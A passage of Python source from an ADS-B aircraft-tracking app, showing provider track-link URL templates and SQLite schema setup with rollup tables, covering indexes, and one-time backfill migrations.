    "flightradar24": {
        "label": "Flightradar24",
        "url": "https://www.flightradar24.com/data/aircraft/{REG_LOWER}",
        "reg_required": True,
    },
    "airnavradar": {
        "label": "AirNavRadar",
        "url": "https://www.airnavradar.com/data/registration/{REG_UPPER}",
        "reg_required": True,
    },
    "planefinder": {
        "label": "PlaneFinder",
        "url": "https://planefinder.net/data/aircraft/{REG_UPPER}",
        "reg_required": True,
    },
}
# Fallback when the chosen provider needs a registration that's not in
# cache, or when an unknown provider is passed in.
TRACK_LINK_FALLBACK = "airplanes_live"


def _render_track_url_template(template: str, hex_code: str, reg: Optional[str]) -> str:
    """Substitute {HEX_UPPER}/{HEX_LOWER}/{REG_UPPER}/{REG_LOWER} placeholders
    into a provider URL template."""
    hex_up = hex_code.upper()
    hex_lo = hex_code.lower()
    reg_up = (reg or "").upper()
    reg_lo = (reg or "").lower()
    return (template
            .replace("{HEX_UPPER}", hex_up)
            .replace("{HEX_LOWER}", hex_lo)
            .replace("{REG_UPPER}", reg_up)
            .replace("{REG_LOWER}", reg_lo))


def _build_track_url(icao: str, provider: str) -> str:
    """Build an external track-link URL for the configured provider.

    Used to build the 'Track' button URL on watchlist and special-aircraft
    notifications. Uses the TRACK_LINK_PROVIDERS registry as the source of
    truth — the frontend reads the same registry via /api/ui-config, so a
    new provider added here automatically shows up in the UI with no code
    changes needed on the frontend side.

    Reads the registration from _ICAO_CACHE but never triggers a fresh
    hexdb lookup — hexdb has a 10-second timeout and this runs on the
    collector thread inside the poll loop. A cache miss simply falls
    back to airplanes.live for that one notification; the cache fills
    naturally as the UI resolves tails over time, so repeat sightings
    of the same aircraft will use the configured provider.
    """
    hex_up = (icao or "").upper().strip()
    if not hex_up:
        return ""

    # Resolve provider; unknown provider → fallback
    cfg = TRACK_LINK_PROVIDERS.get(provider) if provider else None
    if cfg is None:
        cfg = TRACK_LINK_PROVIDERS[TRACK_LINK_FALLBACK]

    # If the provider needs a registration, pull it from cache. A cache
    # miss (not yet resolved, or negative-cached) → fall back.
    reg = None
    if cfg["reg_required"]:
        reg = _ICAO_CACHE.get(hex_up)
        if not reg:
            cfg = TRACK_LINK_PROVIDERS[TRACK_LINK_FALLBACK]

    return _render_track_url_template(cfg["url"], hex_up, reg)


# =============================================================================
# Database
# =============================================================================

def init_db(db_path: str, poll_interval=None):
    """Create tables. all_sightings stores everything; military/watchlist
    store tagged subsets with their extra label columns."""
    conn = _open_db_conn(db_path)
    conn.execute("PRAGMA journal_mode=WAL")

    conn.execute("""
        CREATE TABLE IF NOT EXISTS all_sightings (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            icao TEXT NOT NULL,
            callsign TEXT DEFAULT '',
            speed REAL,
            lat REAL,
            lon REAL,
            altitude REAL,
            aircraft_type TEXT DEFAULT '',
            type_desc TEXT DEFAULT '',
            seen_at INTEGER NOT NULL
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS military_sightings (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            icao TEXT NOT NULL,
            callsign TEXT DEFAULT '',
            speed REAL,
            lat REAL,
            lon REAL,
            altitude REAL,
            aircraft_type TEXT DEFAULT '',
            type_desc TEXT DEFAULT '',
            seen_at INTEGER NOT NULL,
            special_label TEXT DEFAULT ''
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS watchlist_sightings (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            icao TEXT NOT NULL,
            callsign TEXT DEFAULT '',
            speed REAL,
            lat REAL,
            lon REAL,
            altitude REAL,
            aircraft_type TEXT DEFAULT '',
            type_desc TEXT DEFAULT '',
            seen_at INTEGER NOT NULL,
            watchlist_label TEXT DEFAULT ''
        )
    """)
    # Wave 2 — permanent record of the first time each ICAO has ever been seen.
    # Unlike all_sightings (which follows retention policy and gets pruned),
    # seen_aircraft is append-only and never pruned. Used by the Stats tab's
    # "First time seen today" card.
    conn.execute("""
        CREATE TABLE IF NOT EXISTS seen_aircraft (
            icao TEXT PRIMARY KEY,
            first_seen_at INTEGER NOT NULL,
            first_callsign TEXT DEFAULT '',
            first_aircraft_type TEXT DEFAULT ''
        )
    """)
    # Wave 3 — all-time records. Stores one row per record type (furthest_ever,
    # fastest_ever, etc.) with the winning aircraft's details and when the
    # record was set. Incrementally updated by the collector on every poll if
    # the record is beaten. Never pruned.
    conn.execute("""
        CREATE TABLE IF NOT EXISTS stats_records (
            record_type TEXT PRIMARY KEY,
            value REAL NOT NULL,
            icao TEXT DEFAULT '',
            callsign TEXT DEFAULT '',
            aircraft_type TEXT DEFAULT '',
            set_at INTEGER NOT NULL,
            extra TEXT DEFAULT ''
        )
    """)

    # --- v2.50.0: hourly rollups for stats summaries and Search ---
    # Each row is one (icao, hour_bucket) where hour_bucket is the unix
    # timestamp at the top of the hour (epoch / 3600 * 3600). Captures
    # the aggregates needed by the count and group-by queries that the
    # All tab originally drove (Search inherited those query shapes when
    # the All tab was removed in Phase 1D):
    #   - per-aircraft counts and first/last timing (for "since X" display)
    #   - last-known position/altitude/speed/squawk (for current-state row)
    #   - intra-hour extremes (min/max altitude, max speed)
    #
    # Does NOT replace all_sightings — raw sightings stay for queries
    # that need fine-grained position data (range rose, distance
    # histogram, today's extremes that need the exact row that set a
    # peak). Rollup serves the queries where one-row-per-aircraft-per-hour
    # is enough.
    #
    # Populated two ways:
    #   1. Online by the collector on every poll — see record_aircraft_batch
    #   2. Backfilled at startup from existing all_sightings rows, once
    #      per install (idempotent — uses _aerodrome_meta to mark done)
    #
    # See: design doc v2.50.0-design.md, section 4 (schema rationale)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS sightings_hourly (
            icao            TEXT    NOT NULL,
            hour_bucket     INTEGER NOT NULL,
            callsign        TEXT    DEFAULT '',
            aircraft_type   TEXT    DEFAULT '',
            type_desc       TEXT    DEFAULT '',
            sighting_count  INTEGER NOT NULL,
            first_seen_at   INTEGER NOT NULL,
            last_seen_at    INTEGER NOT NULL,
            last_lat        REAL,
            last_lon        REAL,
            last_altitude   REAL,
            last_speed      REAL,
            min_altitude    REAL,
            max_altitude    REAL,
            max_speed       REAL,
            last_squawk     TEXT    DEFAULT '',
            min_nonzero_altitude REAL,  -- v2.87.1: lowest_altitude card source
            PRIMARY KEY (icao, hour_bucket)
        )
    """)
    conn.execute("CREATE INDEX IF NOT EXISTS idx_hourly_bucket ON sightings_hourly(hour_bucket)")
    # v2.50.12: drop idx_hourly_icao_bucket on (icao, hour_bucket DESC).
    # That index was redundant with the table's PRIMARY KEY (icao,
    # hour_bucket), and the DESC direction was never exercised — every
    # production query against sightings_hourly filters on hour_bucket
    # range, none filter or sort on icao alone. SQLite can scan the PK
    # index in either direction efficiently, so the duplicate added
    # write overhead on every collector poll for zero read benefit.
    # DROP IF EXISTS is idempotent — re-attempts on subsequent startups
    # are silent no-ops.
    _drop_old_index(conn, "idx_hourly_icao_bucket")
    # v2.50.11: covering index for the All-tab COUNT(DISTINCT icao) path.
    # The single-column idx_hourly_bucket above is non-covering — SQLite
    # has to do a table fetch for every matching row to read the icao
    # value. With a (hour_bucket, icao) composite the icao is in the
    # index leaf itself, so the count is satisfied entirely by an index
    # scan with no table touches. Symptom that flagged this: on a 465k-
    # raw / 21k-rollup install, all_tab_count_rollup ran 94 ms while
    # all_tab_count_raw ran 66 ms (raw uses the covering idx_all_seen_icao
    # = (seen_at, icao)). Rollup should always win on row count alone;
    # the wrong-shape penalty was the cause.
    conn.execute("CREATE INDEX IF NOT EXISTS idx_hourly_bucket_icao ON sightings_hourly(hour_bucket, icao)")

    # --- v3.4.6: military_hourly + watchlist_hourly rollup tables ---
    # Same shape and purpose as sightings_hourly but tracking the
    # military and watchlist Stats card paths. Reason: the v3.4.3
    # diagnostic on a 5.1 GB / 29M-row install showed military_count
    # 365d running at 483 ms (slowest hot-path query in the set) and
    # watchlist_count 365d at 223 ms. Both are COUNT(DISTINCT icao)
    # over a date range on the raw per-poll tables; both benefit from
    # the same rollup pattern that v2.50.0 applied to all_sightings.
    #
    # Populated two ways (same as sightings_hourly):
    #   1. Online by the collector on every poll that's military/watchlist
    #   2. Backfilled at startup from existing rows, once per install
    #      (idempotent — uses _aerodrome_meta to mark done)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS military_hourly (
            icao            TEXT    NOT NULL,
            hour_bucket     INTEGER NOT NULL,
            callsign        TEXT    DEFAULT '',
            aircraft_type   TEXT    DEFAULT '',
            type_desc       TEXT    DEFAULT '',
            special_label   TEXT    DEFAULT '',
            sighting_count  INTEGER NOT NULL,
            first_seen_at   INTEGER NOT NULL,
            last_seen_at    INTEGER NOT NULL,
            PRIMARY KEY (icao, hour_bucket)
        )
    """)
    # Covering index for the military_count Stats card path: same shape
    # as idx_hourly_bucket_icao on sightings_hourly. With (hour_bucket,
    # icao) the COUNT(DISTINCT icao) WHERE hour_bucket BETWEEN ? AND ?
    # query plan becomes "SEARCH military_hourly USING COVERING INDEX",
    # zero table fetches.
    conn.execute("CREATE INDEX IF NOT EXISTS idx_mil_hourly_bucket_icao ON military_hourly(hour_bucket, icao)")
    # Specials breakdown query (Stats card: top 5 named specials seen
    # in the window) does GROUP BY (icao, special_label) ORDER BY
    # last_seen_at DESC LIMIT 5. A separate index on
    # (hour_bucket, special_label) helps the GROUP BY when
    # special_label is non-empty (the common filter case for the
    # specials card).
    conn.execute("CREATE INDEX IF NOT EXISTS idx_mil_hourly_bucket_special ON military_hourly(hour_bucket, special_label)")

    # watchlist_hourly. PK is THREE-way (icao, hour_bucket, watchlist_label)
    # rather than two-way like military_hourly. Reason: the
    # watchlist_count Stats card query returns BOTH COUNT(DISTINCT icao)
    # AND COUNT(DISTINCT watchlist_label). With a two-way PK we'd lose
    # which labels each ICAO hit across the window. Three-way captures
    # the full cardinality. Row count is bounded by (ICAOs × hours ×
    # labels-per-ICAO) — still ~70× smaller than per-poll raw rows on
    # typical traffic patterns where most aircraft hit one rule.
    conn.execute("""
        CREATE TABLE IF NOT EXISTS watchlist_hourly (
            icao            TEXT    NOT NULL,
            hour_bucket     INTEGER NOT NULL,
            watchlist_label TEXT    NOT NULL,
            callsign        TEXT    DEFAULT '',
            aircraft_type   TEXT    DEFAULT '',
            type_desc       TEXT    DEFAULT '',
            sighting_count  INTEGER NOT NULL,
            first_seen_at   INTEGER NOT NULL,
            last_seen_at    INTEGER NOT NULL,
            PRIMARY KEY (icao, hour_bucket, watchlist_label)
        )
    """)
    # Covering index for the watchlist_count Stats card path.
    conn.execute("CREATE INDEX IF NOT EXISTS idx_watch_hourly_bucket_icao ON watchlist_hourly(hour_bucket, icao)")
    # Covering index for the COUNT(DISTINCT watchlist_label) variant.
    conn.execute("CREATE INDEX IF NOT EXISTS idx_watch_hourly_bucket_label ON watchlist_hourly(hour_bucket, watchlist_label)")

    # v3.4.171: idx_all_seen(seen_at) is dropped, as v2.50.22 dropped
    # idx_mil_seen / idx_watch_seen: idx_all_seen_icao(seen_at, icao) and
    # idx_all_seen_lat_lon(seen_at, ...) both lead with seen_at, so every
    # seen_at range, ORDER BY and retention delete still uses an index (checked
    # by tracing the endpoints' queries and comparing their plans: none became a
    # table scan). It was ~6% of a large file and one more index on every insert
    # and delete; nothing names it in an INDEXED BY hint. The freed pages are
    # reused as the file grows (no VACUUM needed).
    _drop_old_index(conn, "idx_all_seen")
    # The per-aircraft index is idx_all_icao_seen: see ensure_lookup_indexes.
    # v2.50.17: covering indexes for the military_count and watchlist_count
    # Stats card paths. Same shape as the v2.50.11 idx_hourly_bucket_icao
    # fix on sightings_hourly: COUNT(DISTINCT icao) WHERE seen_at BETWEEN ?
    # AND ? on a single-column-on-seen_at index has to fetch each matching
    # row from the table to read the icao value. The (seen_at, icao)
    # composite makes the count an index-only scan, dropping the count
    # query from "USING INDEX" to "USING COVERING INDEX" in the plan.
    conn.execute("CREATE INDEX IF NOT EXISTS idx_mil_seen_icao ON military_sightings(seen_at, icao)")
    conn.execute("CREATE INDEX IF NOT EXISTS idx_watch_seen_icao ON watchlist_sightings(seen_at, icao)")
    # v2.50.22: drop the now-redundant single-column indexes on
    # military_sightings(seen_at) and watchlist_sightings(seen_at). They
    # were originally created to serve range queries on seen_at, but
    # the (seen_at, icao) composites added in v2.50.17 cover those
    # queries identically — seen_at is the leading column, so any
    # WHERE seen_at = ? or WHERE seen_at BETWEEN ? AND ? clause can use
    # the composite. Verified no INDEXED BY hint anywhere in the codebase
    # references these by name. Removing the redundant indexes saves a
    # small amount of disk plus write amplification on inserts. Same
    # cleanup pattern as v2.50.12, which dropped idx_hourly_icao_bucket
    # after idx_hourly_bucket_icao made it redundant. DROP INDEX IF
    # EXISTS is idempotent on fresh installs (where they were never
    # created) and on existing installs (where init_db re-runs at every
    # startup).
    _drop_old_index(conn, "idx_mil_seen")
    _drop_old_index(conn, "idx_watch_seen")
    conn.execute("CREATE INDEX IF NOT EXISTS idx_seen_first ON seen_aircraft(first_seen_at)")

    # --- v2.40.1 migration: squawk column on sightings tables ---
    # Adds the `squawk` column if missing. SQLite doesn't have
    # "ADD COLUMN IF NOT EXISTS", so we catch the "duplicate column"
    # error pattern and continue. Existing rows get NULL. New rows
    # are populated by the collector on each poll.
    for table in ("all_sightings", "military_sightings", "watchlist_sightings"):
        try:
            conn.execute(f"ALTER TABLE {table} ADD COLUMN squawk TEXT DEFAULT ''")
            logger.info(f"Migrated: added squawk column to {table}")
        except sqlite3.OperationalError as e:
            if "duplicate column name" not in str(e).lower():
                raise  # Unexpected error — re-raise
            # Column already exists; idempotent no-op.

    # --- v2.40.1 composite index for the All tab grouping query ---
    # The rewritten /api/all does:
    #   SELECT icao, COUNT(*), MIN(seen_at), MAX(seen_at), ...
    #   FROM all_sightings WHERE seen_at BETWEEN ? AND ? GROUP BY icao
    # A composite (seen_at, icao) index lets SQLite use an index-only scan
    # for the WHERE+GROUP BY, which matters on 7-day windows with heavy
    # traffic (users with 10k+ aircraft/day). Without this index, the
    # planner falls back to a full table scan + sort.
    conn.execute("CREATE INDEX IF NOT EXISTS idx_all_seen_icao ON all_sightings(seen_at, icao)")

    # --- v2.42.13 covering index for range_rose / distance_histogram ---
    # The range_rose and distance_histogram cards on the Stats tab scan
    # every (lat, lon) position in the selected time window (default:
    # 30 days). Without a covering index on (seen_at, lat, lon), SQLite
    # has to read the table rows after the seen_at range scan — on a
    # 3M-row install that's ~10s, the single largest remaining cost on
    # the Stats endpoint after the v2.42.9–v2.42.12 rewrites.
    #
    # With this index, the query becomes an index-only scan: seen_at
    # provides the range filter, lat/lon are covered directly by the
    # index entries, no table read required. The range_rose block in
    # server.py pins the plan via INDEXED BY.
    #
    # Disk cost: roughly 25-30 bytes per row (seen_at INTEGER + two
    # REALs + rowid) plus B-tree overhead. On a 3M-row install that's
    # ~70-90MB of extra index. On a fresh install: zero overhead until
    # rows accumulate.
    #
    # Build cost: ~30-90s on a Pi 4 with a 3M-row table. On a fresh
    # install the CREATE INDEX is effectively instant. We log at WARN
    # when the table is large enough for the build to take noticeable
    # time, so operators watching journalctl see what's happening
    # during the pause. A separate marker (range_index_version) rather
    # than bumping analyze_version so the two concerns stay independent.
    _RANGE_INDEX_MARKER_VERSION = 1
    try:
        row = conn.execute(
            "SELECT value FROM _aerodrome_meta WHERE key = 'range_index_version'"
        ).fetchone()
        current_range_idx_marker = int(row[0]) if row and row[0] else 0
    except sqlite3.OperationalError:
        # Table doesn't exist yet — create it (shared with analyze_version).
        conn.execute("""
            CREATE TABLE IF NOT EXISTS _aerodrome_meta (
                key TEXT PRIMARY KEY,
                value TEXT NOT NULL
            )
        """)
        current_range_idx_marker = 0

    if current_range_idx_marker < _RANGE_INDEX_MARKER_VERSION:
        # Estimate migration time from current row count so the log message
        # can be specific ("on 2,945,816 rows" is more reassuring than a
        # generic "this may take a while" when a user is staring at a
        # service that's stopped responding).
        try:
            row_count = conn.execute(
                "SELECT COUNT(*) FROM all_sightings"
            ).fetchone()[0] or 0
        except sqlite3.OperationalError:
            row_count = 0
        if row_count > 100_000:
            logger.warning(
                f"Building covering index idx_all_seen_lat_lon on "
                f"{row_count:,} rows — first-time migration after upgrade "
                f"to v2.42.13, may take 30-90s on a Pi-class host. "
                f"Service will resume once the build finishes."
            )
        else:
            logger.info(
                f"Creating covering index idx_all_seen_lat_lon "
                f"({row_count:,} rows)…"
            )
        _t_start = time.time()
        conn.execute(
            "CREATE INDEX IF NOT EXISTS idx_all_seen_lat_lon "
            "ON all_sightings(seen_at, lat, lon)"
        )
        _t_elapsed = time.time() - _t_start
        logger.info(
            f"Covering index idx_all_seen_lat_lon built in {_t_elapsed:.1f}s "
            f"— range_rose / distance_histogram queries will now use "
            f"index-only scans"
        )
        conn.execute(
            "INSERT OR REPLACE INTO _aerodrome_meta (key, value) VALUES (?, ?)",
            ("range_index_version", str(_RANGE_INDEX_MARKER_VERSION))
        )

    # --- v2.42.6: run ANALYZE on fresh installs and on schema migrations ---
    # SQLite's query planner uses stats from ANALYZE to estimate index
    # selectivity. Without stats, it falls back to heuristics that work
    # fine on small tables but can misjudge badly once tables grow into
    # the millions of rows. Observed in practice: a Pi user with 3M rows
    # in all_sightings had the planner choose idx_all_icao (ICAO-first)
    # for a seen_at-range query, producing a 20-second table scan where
    # idx_all_seen would have run in milliseconds.
    #
    # Policy: run ANALYZE once when we see a sentinel marker missing, and
    # again whenever new indexes are added (bumping the marker). This
    # avoids penalizing fast restarts with a 30-60s ANALYZE on large DBs.
    # The Performance diagnostics page exposes a manual 'Re-analyze' button
    # for users who want to refresh stats after heavy data churn.
    _ANALYZE_MARKER_VERSION = 1
    try:
        row = conn.execute(
            "SELECT value FROM _aerodrome_meta WHERE key = 'analyze_version'"
        ).fetchone()
        current_marker = int(row[0]) if row and row[0] else 0
    except sqlite3.OperationalError:
        # Table doesn't exist yet — create it
        conn.execute("""
            CREATE TABLE IF NOT EXISTS _aerodrome_meta (
                key TEXT PRIMARY KEY,
                value TEXT NOT NULL
            )
        """)
        current_marker = 0

    if current_marker < _ANALYZE_MARKER_VERSION:
        # On large DBs this may take 30-60s; log so operators can see the
        # service is doing something during that window.
        logger.info(f"Running ANALYZE (marker {current_marker} → {_ANALYZE_MARKER_VERSION})…")
        _t_start = time.time()
        analyze_db(conn)
        _t_elapsed = time.time() - _t_start
        logger.info(f"ANALYZE complete in {_t_elapsed:.1f}s — query planner stats refreshed")
        conn.execute(
            "INSERT OR REPLACE INTO _aerodrome_meta (key, value) VALUES (?, ?)",
            ("analyze_version", str(_ANALYZE_MARKER_VERSION))
        )


    # Backfill seen_aircraft from any existing all_sightings rows. On a brand
    # new install this is a no-op (both tables empty). On upgrades from pre-
    # Wave-2 versions, this ensures aircraft first seen before the upgrade
    # aren't falsely flagged as "first time seen today" by the Stats tab.
    # We only do this if seen_aircraft is empty (first time the table exists),
    # so it's effectively a one-time migration.
    seen_count_row = conn.execute("SELECT COUNT(*) AS n FROM seen_aircraft").fetchone()
    if seen_count_row and seen_count_row[0] == 0:
        backfilled = conn.execute("""
            INSERT OR IGNORE INTO seen_aircraft (icao, first_seen_at, first_callsign, first_aircraft_type)
            SELECT icao, MIN(seen_at) AS first_seen_at,
                   COALESCE((SELECT callsign FROM all_sightings a2
                             WHERE a2.icao = a1.icao ORDER BY seen_at ASC LIMIT 1), '') AS first_callsign,
                   COALESCE((SELECT aircraft_type FROM all_sightings a3
                             WHERE a3.icao = a1.icao ORDER BY seen_at ASC LIMIT 1), '') AS first_type
            FROM all_sightings a1
            GROUP BY icao
        """).rowcount
        if backfilled > 0:
            logger.info(f"Backfilled seen_aircraft with {backfilled} existing ICAOs from all_sightings")

    # Wave 3 — backfill stats_records from existing all_sightings on first
    # upgrade. Only runs if the records table is empty (one-time migration).
    # Also: if any existing stats_records rows have non-numeric 'value' fields
    # (from a prior buggy version), purge them so the next poll can re-seed
    # them cleanly.
    def _is_numeric(v):
        try:
            float(v)
            return True
        except (TypeError, ValueError):
            return False

    bad_rows = conn.execute("SELECT record_type, value FROM stats_records").fetchall()
    for rt, val in bad_rows:
        if not _is_numeric(val):
            conn.execute("DELETE FROM stats_records WHERE record_type = ?", (rt,))
            logger.warning(f"Removed corrupt stats_records row '{rt}' (value was non-numeric: {val!r})")

    rec_count_row = conn.execute("SELECT COUNT(*) AS n FROM stats_records").fetchone()
    if rec_count_row and rec_count_row[0] == 0:
        backfilled_recs = 0

        def _num_or_none(v):
            try:
                return float(v) if v is not None else None
            except (TypeError, ValueError):
                return None

        # Fastest ever (speed > 0). Pull top candidates and pick the first
        # whose speed coerces to a valid number AND passes the quality
        # filters (TIS-B exclusion + type-aware speed ceiling). Without
        # the filters, a transponder-glitched 1010-kt B763 would become
        # the all-time fastest the moment this migration ran on any
        # existing database with that history.
        rows = conn.execute("""
            SELECT icao, callsign, aircraft_type, speed, seen_at
            FROM all_sightings WHERE speed IS NOT NULL
              AND icao NOT LIKE '~%'
            ORDER BY CAST(speed AS REAL) DESC LIMIT 40
        """).fetchall()
        for row in rows:
            v = _num_or_none(row[3])
            if v is None or v <= 0:
                continue
            cap = speed_ceiling_for_type(row[2])
            if v > cap:
                continue
            conn.execute("""INSERT INTO stats_records(record_type,value,icao,callsign,aircraft_type,set_at,extra)
                            VALUES('fastest_ever',?,?,?,?,?,'')""",
                         (v, row[0], row[1], row[2], row[4]))
            backfilled_recs += 1
            break

        # Highest altitude ever — exclude TIS-B pseudo-targets (their
        # altitude is ATC-relayed and often imprecise).
        rows = conn.execute("""
            SELECT icao, callsign, aircraft_type, altitude, seen_at
            FROM all_sightings WHERE altitude IS NOT NULL
              AND icao NOT LIKE '~%'
            ORDER BY CAST(altitude AS REAL) DESC LIMIT 20
        """).fetchall()
        for row in rows:
            v = _num_or_none(row[3])
            if v is not None and altitude_is_plausible(row[2], v):
                conn.execute("""INSERT INTO stats_records(record_type,value,icao,callsign,aircraft_type,set_at,extra)
                                VALUES('highest_altitude_ever',?,?,?,?,?,'')""",
                             (v, row[0], row[1], row[2], row[4]))
                backfilled_recs += 1
                break

        # Lowest altitude ever (excluding ground — altitude > 0). Also
        # exclude TIS-B pseudo-targets — many of them are ground vehicles
        # at airports that would otherwise dominate this record.
        rows = conn.execute("""
            SELECT icao, callsign, aircraft_type, altitude, seen_at
            FROM all_sightings WHERE altitude IS NOT NULL
              AND icao NOT LIKE '~%'
            ORDER BY CAST(altitude AS REAL) ASC LIMIT 20
        """).fetchall()
        for row in rows:
            v = _num_or_none(row[3])
            if v is not None and v > 0:
                conn.execute("""INSERT INTO stats_records(record_type,value,icao,callsign,aircraft_type,set_at,extra)
                                VALUES('lowest_altitude_ever',?,?,?,?,?,'')""",
                             (v, row[0], row[1], row[2], row[4]))
                backfilled_recs += 1
                break

        # Peak simultaneous ever — reconstruct by counting distinct ICAOs
        # per 60-second bucket and taking the max
        row = conn.execute("""
            SELECT MAX(cnt) AS peak, MIN(ts) AS first_ts
            FROM (
                SELECT COUNT(DISTINCT icao) AS cnt, seen_at/60 AS bucket, MIN(seen_at) AS ts
                FROM all_sightings GROUP BY bucket
            )
        """).fetchone()
        if row and row[0]:
            peak = _num_or_none(row[0])
            if peak is not None:
                conn.execute("""INSERT INTO stats_records(record_type,value,icao,callsign,aircraft_type,set_at,extra)
                                VALUES('peak_simultaneous_ever',?,'',?,'',?,'')""",
                             (peak, f"{int(peak)} aircraft", row[1] or int(time.time())))
                backfilled_recs += 1
        # Note: furthest_ever cannot be backfilled because we don't know the
        # historical receiver location. It starts fresh from the next poll.

        if backfilled_recs > 0:
            logger.info(f"Backfilled {backfilled_recs} all-time records from all_sightings history")

    # A record stored under looser rules corrects itself here, on every start.
    try:
        heal_all_time_records(conn, speed_agree_window(poll_interval))
    except sqlite3.OperationalError:
        # Tables don't exist yet: nothing to heal.
        pass

    # v2.49.0: persistent cache for ICAO→registration lookups resolved via
    # hexdb.io. Survives restarts so we don't re-request every registration
    # on every service bounce. Negative entries (hexdb said no) are stored
    # too, to prevent re-asking about ICAOs hexdb doesn't know.
    #
    # last_outcome distinguishes positive vs negative at a glance without
    # parsing registration (NULL means 'we looked up and hexdb said no').
    # Network errors are NOT persisted here — they're logged in hexdb_events
    # but the cache only records settled outcomes so the next lookup retries.
    conn.execute("""
        CREATE TABLE IF NOT EXISTS hexdb_cache (
            icao TEXT PRIMARY KEY,
            registration TEXT,
            resolved_at INTEGER NOT NULL,
            last_outcome TEXT NOT NULL,
            hit_count INTEGER DEFAULT 0,
            last_hit_at INTEGER,
            registered_owner TEXT,
            manufacturer TEXT,
            type_code TEXT
        )
    """)
    conn.execute("CREATE INDEX IF NOT EXISTS idx_hexdb_resolved_at ON hexdb_cache(resolved_at)")

    # Rolling events log: one row per cache hit or miss so the Status card
    # can show exact 24-hour counts. Pruned to HEXDB_EVENTS_RETENTION_DAYS
    # by cleanup_old_data so the table stays bounded even in long-running
    # installs. Indexed on ts for the WHERE ts >= now-86400 queries.
    conn.execute("""
        CREATE TABLE IF NOT EXISTS hexdb_events (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            ts INTEGER NOT NULL,
            kind TEXT NOT NULL,
            icao TEXT
        )
    """)
    conn.execute("CREATE INDEX IF NOT EXISTS idx_hexdb_events_ts ON hexdb_events(ts)")

    conn.commit()
    conn.close()

    # One-time rollup backfills (v2.50.0 sightings_hourly, v3.4.6
    # military_hourly + watchlist_hourly) for databases that predate them.
    # They run SYNCHRONOUSLY, one after another, before init_db returns,
    # because main.py applies the schema migrations right after init_db and
    # migrations v1 (step 5d, seen_aircraft.sighting_count), v5
    # (min_nonzero_altitude) and v16 (rollup type cleanup) READ these
    # rollups — they have to be complete first. (They used to run in
    # background threads beside the migrations: a backfill holds the write
    # lock for its whole INSERT…SELECT, so on an old database the migration
    # hit "database is locked", startup exited, the service restarted, the
    # backfill started over — a restart loop with no web UI.)
    # No-ops once each _aerodrome_meta flag is set (every install since
    # v3.4.6 that has finished a start). A failed backfill leaves its flag
    # unset and its phase "error": main.py then refuses to migrate (see
    # rollup_backfill_incomplete) and the next start retries.
    _backfill_hourly_if_needed(db_path)
    _backfill_military_if_needed(db_path)
    _backfill_watchlist_if_needed(db_path)

    logger.info(f"Database initialized at {db_path}")


# v2.50.0: module-level state for the rollup backfill. Tracks whether the
# migration is in progress, complete, or hasn't started; exposed via
# get_hourly_backfill_status() for the Status page and for the server's
# All-tab query path to decide rollup-vs-raw.
_hourly_backfill_state = {
    "phase": "unknown",       # "unknown" | "complete" | "skipped" | "error"
    "started_at": None,
    "finished_at": None,
    "rows_processed": 0,
    "rows_total": None,
    "error": None,
}
_hourly_backfill_lock = threading.Lock()

# Busy timeout for startup-time writers (rollup backfills, schema
# migrations). Nothing else should hold the database at that point; if
# something does (a sqlite3 shell, a stray process), wait for it instead of
# failing after Python's 5 s default and crash-looping the service.
_STARTUP_DB_TIMEOUT = 60.0

# The _aerodrome_meta flags the one-time rollup backfills set when they
# finish. main.py refuses to migrate a database while any is unset.
ROLLUP_BACKFILL_FLAGS = ("hourly_rollup_backfilled", "military_hourly_backfilled",
                         "watchlist_hourly_backfilled")


def rollup_backfill_incomplete(db_path: str) -> List[str]:
    """The ROLLUP_BACKFILL_FLAGS not yet set to '1' (all three when the meta
    table can't be read). Read-only; waits up to 60 s for a lock."""
    try:
        conn = sqlite3.connect(db_path, timeout=_STARTUP_DB_TIMEOUT)
    except sqlite3.Error:
        return list(ROLLUP_BACKFILL_FLAGS)
    try:
        rows = dict(conn.execute(
            "SELECT key, value FROM _aerodrome_meta WHERE key IN (?, ?, ?)",
            ROLLUP_BACKFILL_FLAGS).fetchall())
    except sqlite3.Error:
        return list(ROLLUP_BACKFILL_FLAGS)
    finally:
        conn.close()
    return [k for k in ROLLUP_BACKFILL_FLAGS if rows.get(k) != "1"]


def get_hourly_backfill_status() -> Dict[str, Any]:
    """Return a snapshot of the rollup backfill state. Safe to call
    from any thread."""
    with _hourly_backfill_lock:
        return dict(_hourly_backfill_state)


def _backfill_hourly_if_needed(db_path: str) -> None:
    """Build the sightings_hourly rollup from existing rows if this database
    predates it. Runs synchronously (see init_db). Idempotent — checks
    _aerodrome_meta to see if it has already run on this install."""
    global _hourly_backfill_state

    # Quick synchronous check: has this migration already run?
    try:
        conn = _open_db_conn(db_path, timeout=_STARTUP_DB_TIMEOUT)
        # Ensure the meta table exists (other migrations also use it,
        # but we shouldn't depend on order).
        conn.execute("""
            CREATE TABLE IF NOT EXISTS _aerodrome_meta (
                key TEXT PRIMARY KEY, value TEXT NOT NULL
            )
        """)
        row = conn.execute(
            "SELECT value FROM _aerodrome_meta WHERE key = 'hourly_rollup_backfilled'"
        ).fetchone()
        if row and row[0] == "1":
            with _hourly_backfill_lock:
                _hourly_backfill_state.update({"phase": "complete"})
            conn.close()
            return

        # Estimate total work — gives the UI something to show progress
        # against. COUNT(*) on all_sightings is cheap if the index is
        # there but slow on a freshly-restored Pi-scale DB; cap the
        # query time with a reasonable timeout via the SQL itself.
        # A failed COUNT is an error, never "no rows": marking the rollup
        # built without building it would let the migrations stamp
        # lifetime counts computed from an empty rollup. The outer except
        # records the error and leaves the flag unset (the next start retries).
        try:
            n_rows = conn.execute("SELECT COUNT(*) FROM all_sightings").fetchone()[0]
        finally:
            conn.close()
    except Exception as e:
        logger.warning(f"Could not check hourly_rollup_backfilled state: {e}")
        with _hourly_backfill_lock:
            _hourly_backfill_state.update({"phase": "error", "error": str(e)})
        return

    # If there's no data yet (fresh install), no backfill is needed —
    # the online write path in fetch_and_store will populate the rollup
    # going forward. Mark as complete immediately.
    if n_rows == 0:
        try:
            conn = _open_db_conn(db_path, timeout=_STARTUP_DB_TIMEOUT)
            conn.execute(
                "INSERT OR REPLACE INTO _aerodrome_meta (key, value) VALUES (?, ?)",
                ("hourly_rollup_backfilled", "1"),
